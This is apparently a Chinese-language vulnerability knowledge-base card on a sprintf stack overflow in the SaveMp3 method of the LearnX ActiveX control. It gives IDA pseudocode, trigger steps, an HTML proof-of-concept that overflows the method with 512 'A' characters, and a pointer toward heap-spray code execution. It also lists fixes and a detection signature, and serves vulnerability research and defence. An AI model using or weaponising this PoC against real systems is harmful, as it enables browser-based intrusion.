---
id: binary-pwn-stack-learnx-savemp3-sprintf-stack-overflow
title: LearnX 控件 SaveMp3 的 sprintf 栈溢出：页面输入直接写进 0x240+ 字节栈缓冲，512 个 A 即可触发
type: scenario
domain: binary
path: binary/pwn/stack
technique: learnx-savemp3-sprintf-stack-overflow
tags:
- activex
- ocx
- stack-overflow
- windows
- sprintf
- com
- ie
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1381
  verified_at: '2026-12-18T21:48:52+08:00'
  notes: 已对照原文及截图22核对：SaveMp3(void *this, int input) 开头 sprintf(&v13,aS,input,off_2E7C1A4)、v13 位于 [ebp-240h]、512 个 A 的 PoC 与原文一致；卡片已如实标注原文未给 EIP 控制/利用链、confidence 记 medium；属同控件同溢出模式的独立接口，非 DoS 资源耗尽类。
url: /docs/binary/pwn/stack/binary-pwn-stack-learnx-savemp3-sprintf-stack-overflow/
draft: false
kb_aliases:
- LearnX SaveMp3 栈溢出
- SaveMp3 sprintf 溢出
- LEARNXLib.LearnX SaveMp3
- ActiveX SaveMp3 栈溢出
---

## 一句话结论

LearnX.ocx（`LEARNXLib.LearnX`，CLSID `31F4B58F-5981-488D-94A6-6CA7AC034FAC`）的 ActiveX 方法 `SaveMp3` 在函数开头 `sprintf(&v13, aS, input, off_2E7C1A4)` 把页面传入的字符串写进栈缓冲 `v13`（`[esp+4h] [ebp-240h]`，约 0x240 字节）而无长度检查 → 栈溢出；原文用 512 个 `A` 调 `target.SaveMp3(buf)` 作 PoC（原文只给 IDA 伪代码与 PoC，未贴调试/EIP 截图）。

## 原理

- **函数签名**：`signed int __thiscall SaveMp3(void *this, int input)`，由 LearnX.ocx 的 COM 方法表暴露，页面 `target.SaveMp3(str)` 可直接调用。
- **溢出点**（IDA 伪代码，原文截图）：
  ```c
  char v13;   // [esp+4h] [ebp-240h]
  ...
  v20 = &v12;
  v19 = this;
  v12 = off_2E7C1A4;
  v21 = 0;
  sprintf(&v13, aS, input, off_2E7C1A4);   // 调用 sprintf 往栈内写数据，栈空间为 0x240+，栈溢出
  sprintf(&String, aSWav, input);
  if ( *(v19 + 160) )
  ```
  原文注释：“调用 sprintf 往栈内写数据，栈空间为 0x240+，栈溢出”。和同控件 `LoadWaveFile` 的溢出一样：把请求字符串直接 `sprintf` 进固定栈缓冲，无长度限制。
- **与 LoadWaveFile 的区别**：本函数不需要经过文件打开分支，函数开头就 `sprintf`；`input` 只被当作 `%s` 参数。
- **原文验证程度**：只给了函数伪代码与 512 个 `A` 的 PoC（`alert(target)` 后 `target.SaveMp3(buf)`），没有给出 EIP 控制/偏移/利用链；因此 confidence 记 medium。

## 触发条件

- 装了 LearnX 控件（CLSID `31F4B58F-5981-488D-94A6-6CA7AC034FAC`）的 IE / ActiveX 宿主；
- 页面可调 `target.SaveMp3(str)`，传入超长字符串（原文 PoC 用 512 个 `A`）。

## 利用步骤

1. COMRaider 打开 LearnX.ocx，确认方法列表里有 `SaveMp3`；
2. IDA 看 `SaveMp3` 伪代码开头：`sprintf(&v13, aS, input, off_2E7C1A4)` 的 `v13` 位于 `[ebp-240h]`，无长度校验；
3. 页面里 `alert(target)` 暂停（方便挂调试器），`buf` 填 512 个 `'A'` 后调 `target.SaveMp3(buf)` 触发；
4. 原文未继续做利用；如需 RCE，可参照同控件 LoadWaveFile 的堆喷 + 返回地址覆盖思路（原文没给 SaveMp3 的返回地址偏移）。

## PoC

```html
<html>
Test Exploit page
<object classid='clsid:31F4B58F-5981-488D-94A6-6CA7AC034FAC' id='target' ></object>
<script>

var buf = '';
while (buf.length < 512){
    buf += 'A';
}
alert(target);
target.SaveMp3(buf);
</script>
</html>
```

## 变体与关联

- 同控件同模式：[[binary-pwn-stack-learnx-loadwavefile-sprintf-stack-overflow-heapspray]]（LoadWaveFile 的 `sprintf("%s%s")` 溢出 + 堆喷到 shellcode，已完整利用）、[[pentest-initial-access-activex-rundoscommand-method-command-exec]]（RunDosCommand 命令执行）、[[binary-pwn-learnx-cmpgetwordscore-index-oob-read-leak]]（CMPGetWordScore 越界读）。
- 同类 ActiveX 栈溢出：[[binary-pwn-stack-win32-activex-autopic-seh-heapspray-0d0d0d0d]]、[[binary-pwn-stack-cve-2008-0015-msvidctl-andbuff-readfile-seh-heapspray]]。
- 边界：原文未给 SaveMp3 的 EIP 控制证据与利用链，仅到“认定栈溢出 + PoC”。

## 检测与防御

- 修复：`sprintf` 改 `snprintf` 并限制长度，或不用栈缓冲拼 `input`；对页面传入的 `input` 做长度上限校验。
- 防御：不装/注销 LearnX.ocx、给 CLSID 打 Killbit、IE 对不受信站点禁用 ActiveX。
- 检测：HTML 中出现 `clsid:31F4B58F-5981-488D-94A6-6CA7AC034FAC` 与 `SaveMp3`；`SaveMp3` 入参为超长重复字符。
